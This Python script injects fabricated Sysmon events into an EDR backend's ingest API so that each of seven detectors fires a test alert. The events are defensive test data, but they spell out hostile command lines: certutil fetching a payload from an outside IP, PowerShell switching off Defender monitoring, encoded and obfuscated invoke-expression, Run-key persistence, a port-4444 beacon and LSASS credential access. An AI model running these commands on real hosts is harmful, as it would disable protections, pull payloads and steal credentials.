#!/usr/bin/env python3
"""
inject_logs.py — fire PRE-POISONED logs at the EDR backend to make the real
detectors trigger real alerts, WITHOUT needing WinRM, Sysmon, or live agents.

Each payload is a hand-crafted Sysmon event shaped to trip exactly one detector
in src/backend/app/detection/rules.py. They are POSTed to the backend's normal
ingest endpoint, so the server processes them exactly as if a client sent them:

    POST /api/ingest/json/{client_id}   ->  IngestionService -> DummyPipeline
                                            -> detectors -> alerts.json

This file is intentionally self-contained (stdlib only) so you can copy it onto
any box that can reach the backend and run it.

USAGE
-----
    python inject_logs.py <backend>            # one of every attack (7 alerts+)
    python inject_logs.py <backend> 20         # 20 random attacks
    python inject_logs.py 192.168.100.53 10    # bare IP is fine (port 8000 assumed)

Examples of <backend>: 192.168.100.53 | 192.168.100.53:8000 | http://host:8000
"""
import json
import random
import sys
import urllib.request

# Clients to attribute the attacks to (matches the EDR fleet).
#   .156/.161/.165 = Windows clients, .177 = Linux client (auditd)
CLIENTS = ["192.168.100.156", "192.168.100.161", "192.168.100.165", "192.168.100.177"]
_PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
_CMD = r"C:\Windows\System32\cmd.exe"
_EXT = "45.77.12.9"   # public IP, NOT the TungTung demo IP -> no server popup

# script -> (technique, expected detector, [poisoned sysmon events])
ATTACKS = {
    "c2_beacon.py": ("T1071", "C2 Port Detector", lambda ip: [{
        "event_type": "sysmon", "event_id": "3",
        "EventData": {"Image": r"C:\Users\Public\beacon.exe", "SourceIp": ip,
                      "SourcePort": "49712", "DestinationIp": _EXT,
                      "DestinationPort": "4444", "Protocol": "tcp"}}]),
    "encoded_powershell.py": ("T1059.001", "Suspicious Command-Line", lambda ip: [{
        "event_type": "sysmon", "event_id": "1",
        "EventData": {"Image": _PS, "ParentImage": _CMD,
                      "CommandLine": "powershell.exe -NoProfile -EncodedCommand SQBFAFgA"}}]),
    "registry_persistence.py": ("T1547.001", "Registry Persistence", lambda ip: [{
        "event_type": "sysmon", "event_id": "13",
        "EventData": {"Image": r"C:\Windows\System32\reg.exe",
                      "TargetObject": r"HKU\S-1-5-21-1\Software\Microsoft\Windows\CurrentVersion\Run\EDRDemo",
                      "Details": r"C:\Users\Public\beacon.exe"}}]),
    "lolbin_certutil.py": ("T1105", "LOLBIN Abuse Detector", lambda ip: [{
        "event_type": "sysmon", "event_id": "1",
        "EventData": {"Image": r"C:\Windows\System32\certutil.exe", "ParentImage": _CMD,
                      "CommandLine": r"certutil.exe -urlcache -split -f http://" + _EXT +
                                     r"/payload.txt C:\Windows\Temp\payload.txt"}}]),
    "defender_disable.py": ("T1562.001", "AV / Defender Tampering", lambda ip: [{
        "event_type": "sysmon", "event_id": "1",
        "EventData": {"Image": _PS, "ParentImage": _CMD,
                      "CommandLine": "powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true"}}]),
    "obfuscated_cmd.py": ("T1027", "Obfuscated Command-Line", lambda ip: [{
        "event_type": "sysmon", "event_id": "1",
        "EventData": {"Image": _PS, "ParentImage": _CMD,
                      "CommandLine": "powershell.exe -Command i`n`v`o`k`e`-`e`x`p`r`e`s`s`i`o`n"}}]),
    "lsass_access.py": ("T1003.001", "LSASS Access / Credential Dump", lambda ip: [{
        "event_type": "sysmon", "event_id": "10",
        "EventData": {"Image": r"C:\Users\Public\proc.exe",
                      "SourceImage": r"C:\Users\Public\proc.exe",
                      "TargetImage": r"C:\Windows\System32\lsass.exe",
                      "GrantedAccess": "0x1410"}}]),
}


def normalize(backend: str) -> str:
    if not backend.startswith("http"):
        backend = "http://" + backend
    if backend.count(":") < 2:            # no explicit port -> default 8000
        backend += ":8000"
    return backend.rstrip("/")


def post(base: str, client_id: str, events: list) -> tuple:
    url = f"{base}/api/ingest/json/{client_id}?hostname=inject-logs"
    body = json.dumps({"source": "InjectLogs", "messages": events}).encode("utf-8")
    req = urllib.request.Request(url, data=body,
                                 headers={"Content-Type": "application/json"}, method="POST")
    with urllib.request.urlopen(req, timeout=15) as r:
        return r.status, r.read().decode("utf-8", "replace")


def main() -> int:
    if len(sys.argv) < 2:
        print(__doc__)
        return 1
    base = normalize(sys.argv[1])
    scripts = list(ATTACKS)
    if len(sys.argv) >= 3:
        count = int(sys.argv[2])
        plan = [random.choice(scripts) for _ in range(count)]
    else:
        plan = scripts                      # one of each

    print(f"Target backend : {base}")
    print(f"Attacks to send: {len(plan)}\n")
    ok = 0
    for script in plan:
        tech, detector, builder = ATTACKS[script]
        ip = random.choice(CLIENTS)
        events = builder(ip)
        try:
            status, text = post(base, ip, events)
            triggered = json.loads(text).get("alerts_triggered", "?")
            print(f"  [{status}] {tech:10s} {script:24s} -> {ip}  "
                  f"(expect '{detector}', alerts_triggered={triggered})")
            ok += 1
        except Exception as exc:            # noqa: BLE001
            print(f"  [ERR] {script:24s} -> {ip}: {type(exc).__name__}: {exc}")
    print(f"\nDone: {ok}/{len(plan)} batches accepted. Check GET {base}/api/alerts")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
